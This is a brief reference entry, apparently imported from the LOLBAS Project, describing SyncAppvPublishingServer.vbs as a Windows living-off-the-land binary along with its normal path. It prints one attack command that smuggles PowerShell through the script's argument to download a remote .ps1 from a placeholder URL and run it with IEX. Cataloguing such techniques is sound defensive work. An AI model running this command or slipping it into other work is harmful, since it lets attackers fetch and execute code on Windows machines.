---
title: "Syncappvpublishingserver.vbs (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, execute]
---
# Syncappvpublishingserver.vbs

Script used related to app-v and publishing server

## How attackers use it
- **Execute** (T1216.002): Inject PowerShell script code with the provided arguments
  `SyncAppvPublishingServer.vbs "n;((New-Object Net.WebClient).DownloadString('{REMOTEURL:.ps1}') | IEX"`

## Normal locations
- `C:\Windows\System32\SyncAppvPublishingServer.vbs`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
